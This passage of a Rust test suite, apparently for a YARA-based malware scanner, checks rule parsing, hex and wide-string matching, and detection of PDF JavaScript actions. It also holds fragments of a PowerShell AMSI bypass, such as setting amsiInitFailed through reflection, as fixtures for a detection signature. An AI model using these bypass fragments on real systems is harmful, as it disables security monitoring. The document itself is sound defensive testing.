        let mut req_red = make_test_request("red.bin", b"SECRET_MARKER".to_vec(), prov);
        req_red.file_info.classification = "TLP:RED".to_string();
        let out_red = svc.execute(&req_red).await.unwrap();
        assert_eq!(out_red.sections.len(), 2);
        assert_eq!(out_red.total_score(), 1200);
    }

    #[test]
    fn meta_score_clamps_negative_and_overflowing_values() {
        let mut neg = BTreeMap::new();
        neg.insert("score".to_string(), MetaValue::Int(-2_000_000_000));
        assert_eq!(meta_score(&neg), 0);

        let mut overflow = BTreeMap::new();
        overflow.insert("score".to_string(), MetaValue::Int(2_147_483_648));
        assert_eq!(meta_score(&overflow), 2000);

        let mut neg_str = BTreeMap::new();
        neg_str.insert("score".to_string(), MetaValue::Str("-500".to_string()));
        assert_eq!(meta_score(&neg_str), 0);
    }

    #[test]
    fn hex_matcher_handles_decoy_padding_caps_tokens_and_avoids_stack_overflow() {
        let rule = |hex: &str| format!("rule r {{ strings: $h = {{ {hex} }} condition: $h }}");
        // 1. Oversized hex pattern rejected at parse time
        assert!(parse_yara_rules(&rule(&format!("41 {} 42", "[0-0] ".repeat(1030)))).is_err());

        // 2. Many jumps neither overflow the stack nor try every combination
        let start = std::time::Instant::now();
        let many = rule(&format!("41 {} 42", "[0-200] 41 ".repeat(100)));
        let many = parse_yara_rules(&many).unwrap();
        assert!(evaluate_rule(&many[0], &[0x41; 3000]).unwrap().is_none());
        let far = rule("41 [0-] 42 [1000-2000] ( 43 | 44 45 ) [2] 46");
        let far = parse_yara_rules(&far).unwrap();
        let data = [&b"A...."[..], b"B", &[b'.'; 1500], b"DE..F"].concat();
        let hit = evaluate_rule(&far[0], &data).unwrap().unwrap();
        assert_eq!(
            (hit.matches[0].offset, hit.matches[0].length),
            (0, data.len())
        );
        assert!(evaluate_rule(&far[0], &data[..data.len() - 1])
            .unwrap()
            .is_none());
        assert!(start.elapsed().as_secs() < 20, "{:?}", start.elapsed());

        // 3. Decoy padding ahead of real payload still matches via linear-time hex regex
        let rules = parse_yara_rules(
            r#"
rule Hex_With_Decoy {
    strings:
        $h = { 4D 5A [1-4] DE AD BE EF }
    condition:
        $h
}
"#,
        )
        .unwrap();
        let compiled = CompiledYaraRuleset::compile(rules);
        let mut payload = [0x4D, 0x5A].repeat(20_000);
        payload.extend_from_slice(&[0x4D, 0x5A, 0x11, 0x22, 0xDE, 0xAD, 0xBE, 0xEF]);
        let hits = compiled.scan(&payload);
        assert_eq!(hits.len(), 1);
    }

    #[test]
    fn wide_regex_matches_odd_offsets_and_preserves_true_offsets() {
        let rules = parse_yara_rules(
            r#"
rule Wide_Odd_Offset {
    strings:
        $w = /SecretCmd/i wide
    condition:
        $w and @w == 7
}
"#,
        )
        .unwrap();
        let compiled = CompiledYaraRuleset::compile(rules.clone());

        // 7 non-null prefix bytes so UTF-16LE "SecretCmd" starts at odd offset 7
        let mut data = vec![b'X', b'Y', b'Z', b'1', b'2', b'3', b'4'];
        for &b in b"SecretCmd" {
            data.push(b);
            data.push(0x00);
        }

        let hits = compiled.scan(&data);
        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].matches[0].offset, 7);
        assert_eq!(hits[0].matches[0].length, 18);
    }

    #[test]
    fn eval_of_set_deduplicates_repeated_wildcards() {
        let mut strings_src = String::new();
        for i in 0..50 {
            strings_src.push_str(&format!("$s{i} = \"needle_{i}\" ascii\n"));
        }
        let wilds = vec!["$*"; 200].join(", ");
        let rule_src = format!(
            "rule Wildcard_Dedup {{\nstrings:\n{strings_src}condition:\n2 of ({wilds})\n}}"
        );
        let rules = parse_yara_rules(&rule_src).unwrap();
        let compiled = CompiledYaraRuleset::compile(rules);
        // Only 1 unique string matches -> repeated $* must NOT double-count it as 2!
        assert!(compiled.scan(b"needle_0").is_empty());
        // 2 unique strings match -> fires!
        assert_eq!(compiled.scan(b"needle_0 needle_1").len(), 1);
    }

    #[test]
    fn whole_condition_is_evaluated_and_unsupported_syntax_is_refused() {
        let rule = |cond: &str| {
            parse_yara_rules(&format!(
                "rule r {{ strings: $mz = \"MZ\" $evil = \"evil\" condition: {cond} }}"
            ))
            .unwrap()
            .remove(0)
        };
        let hit = |cond: &str, data: &[u8]| evaluate_rule(&rule(cond), data).unwrap().is_some();
        // Used to evaluate as just `$mz`.
        assert!(!hit("$mz at 0 and $evil", b"MZ plain"));
        assert!(hit("$mz at 0 and $evil", b"MZ evil"));
        assert!(!hit("$mz at 0", b"xxMZ"));
        assert!(hit("$evil in (2..10)", b"MZ evil"));
        assert!(!hit("($evil in (0..2))", b"MZ evil"));
        assert!(check_rule(&rule("$mz at 0 and #evil > 1")).is_ok());
        for bad in [
            "$mz and pe.is_pe",
            "$mz $evil",
            "$other",
            "any of ($other*)",
            "$",
            "other_rule",
            "for any i in (1..2) ( $mz )",
            "i == 1",
            "$mz at",
            "1.5 < 2",
            "\"a\" contains \"b\"",
        ] {
            assert!(check_rule(&rule(bad)).is_err(), "{bad}");
        }
    }

    #[test]
    fn a_string_that_would_be_misread_is_refused() {
        for bad in [
            "$a = \"evil\" rot13",
            "$a = \"evil\" nocase xor",
            "$a = \"ab\" base64",
            "$a = \"\"",
            "$a = \"evil\" $a = \"good\"",
            "$a = /evil/x",
            "$a = /ev[il/",
            "$a = /evil/ xor",
            "$a = { 41 4 }",
            "$a = { [2] 41 }",
            "$a = { 41 ( 42 | ) }",
            "$a = { 41 ( 42 [2-] 43 | 44 ) }",
            "$a = { 41 [3-2] 42 }",
            "$a = { 41 42 } nocase",
            "$a = \"evil\" stray",
        ] {
            let source = format!("rule r {{ strings: {bad} condition: any of them }}");
            let checked = parse_yara_rules(&source).and_then(|rules| check_rules(&rules));
            assert!(checked.is_err(), "{bad}");
        }
    }

    #[test]
    fn rules_of_one_signature_can_refer_to_each_other() {
        let first = make_custom_sig(
            "first",
            "First",
            "private rule is_small { condition: filesize < 5 }
             rule small_a { strings: $a = \"a\" condition: is_small and $a }",
        );
        let second = make_custom_sig(
            "second",
            "Second",
            "global rule has_b { strings: $b = \"b\" condition: $b } rule any { condition: true }",
        );
        for signature in [&first, &second] {
            check_rules(&parse_yara_rules(&signature.data).unwrap()).unwrap();
        }
        let ruleset = CompiledYaraRuleset::compile_signatures(&[first, second]);
        let names = |data: &[u8]| -> Vec<String> {
            let hits = ruleset.scan(data).into_iter();
            hits.map(|hit| hit.rule.name).collect()
        };
        assert_eq!(names(b"a"), ["small_a"]);
        assert_eq!(names(b"aaaaaa"), [""; 0]);
        assert_eq!(names(b"ab"), ["small_a", "has_b", "any"]);
        for alone in [
            "private rule a { condition: true }",
            "global rule a { condition: true }",
        ] {
            assert!(check_rules(&parse_yara_rules(alone).unwrap()).is_err());
        }
    }

    fn pdf_js_rule(body: &str) -> YaraRule {
        parse_yara_rules(body).unwrap().remove(0)
    }

    #[test]
    fn pdf_js_rule_ignores_bare_name_bytes_in_binary_data() {
        // GRiCk playbook false positive: `/AA` and `/JS` appeared by chance in Flate data.
        let data = b"%PDF-1.7\n5 0 obj\n<< /Length 40 /Filter /FlateDecode >>\nstream\n\x9c\xe6'/AA\xd6_k\x9e\xff w/JSc^N6 Hn\nendstream\nendobj\n%%EOF";
        assert!(evaluate_rule(&pdf_js_rule(PDF_JS_RULE_V1), data)
            .unwrap()
            .is_some());
        assert!(evaluate_rule(&pdf_js_rule(PDF_JS_RULE_V2), data)
            .unwrap()
            .is_none());
    }

    #[test]
    fn pdf_js_rule_still_matches_real_actions() {
        let cases: &[&[u8]] = &[
            b"%PDF-1.7\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>",
            b"%PDF-1.7\n<< /AA << /O 7 0 R >> >> 7 0 obj << /S/JavaScript/JS 8 0 R >>",
            b"%PDF-1.7\n<< /OpenAction [3 0 R /Fit] /Names << /JS <6170702e616c657274> >> >>",
            // PDF comments are valid token separators.
            b"%PDF-1.7\n<< /OpenAction%c\n2 0 R >> 2 0 obj << /S%c\n/JavaScript /JS%c\n(app.alert(1)) >>",
            b"%PDF-1.7\n<< /AA%c\n<< /O 7 0 R >> >> 7 0 obj << /S /JavaScript /JS 8%c\n0 R >>",
        ];
        let rule = pdf_js_rule(PDF_JS_RULE_V3);
        for c in cases {
            assert!(
                evaluate_rule(&rule, c).unwrap().is_some(),
                "{}",
                String::from_utf8_lossy(c)
            );
        }
    }

    #[test]
    fn a_program_that_uses_amsi_or_events_does_not_switch_them_off() {
        let rule = default_signatures()
            .into_iter()
            .find(|s| s.id == "gantry_amsi_etw_bypass")
            .unwrap();
        assert!(superseded_builtin_signature_bodies()
            .iter()
            .any(|(id, body)| *id == rule.id && *body != rule.data));
        let rule = parse_yara_rules(&rule.data).unwrap().remove(0);
        let matches = |data: &str| evaluate_rule(&rule, data.as_bytes()).unwrap().is_some();
        for bypass in [
            "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')",
            "$x.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
            "$a = GetProcAddress $lib \"AmsiScanBuffer\"",
            "MZ.. amsi.dll AmsiScanBuffer VirtualProtect GetProcAddress",
            "MZ.. ntdll.dll EtwEventWrite NtProtectVirtualMemory",
            "MZ.. System.Management.Automation.AmsiUtils",
        ] {
            assert!(matches(bypass), "{bypass}");
        }
        for ordinary in [
            "MZ.. EtwEventRegister EtwEventWrite VirtualProtect GetProcAddress",
            "MZ.. AmsiInitialize AmsiScanBuffer VirtualProtect",
            "MZ.. amsiInitFailed",
            "MZ.. EtwEventWrite",
        ] {
            assert!(!matches(ordinary), "{ordinary}");
        }
    }

    #[test]
    fn superseded_pdf_js_body_is_the_rule_shipped_before_v2() {
        let current = default_signatures()
            .into_iter()
            .find(|s| s.id == "gantry_pdf_js")
            .unwrap();
        assert_eq!(current.data, PDF_JS_RULE_V3.trim());
        assert!(superseded_builtin_signature_bodies()
            .iter()
            .any(|(id, body)| *id == "gantry_pdf_js" && body.trim() == PDF_JS_RULE_V1.trim()));
        assert!(superseded_builtin_signature_bodies()
            .iter()
            .any(|(id, body)| *id == "gantry_pdf_js" && body.trim() == PDF_JS_RULE_V2.trim()));
    }
}
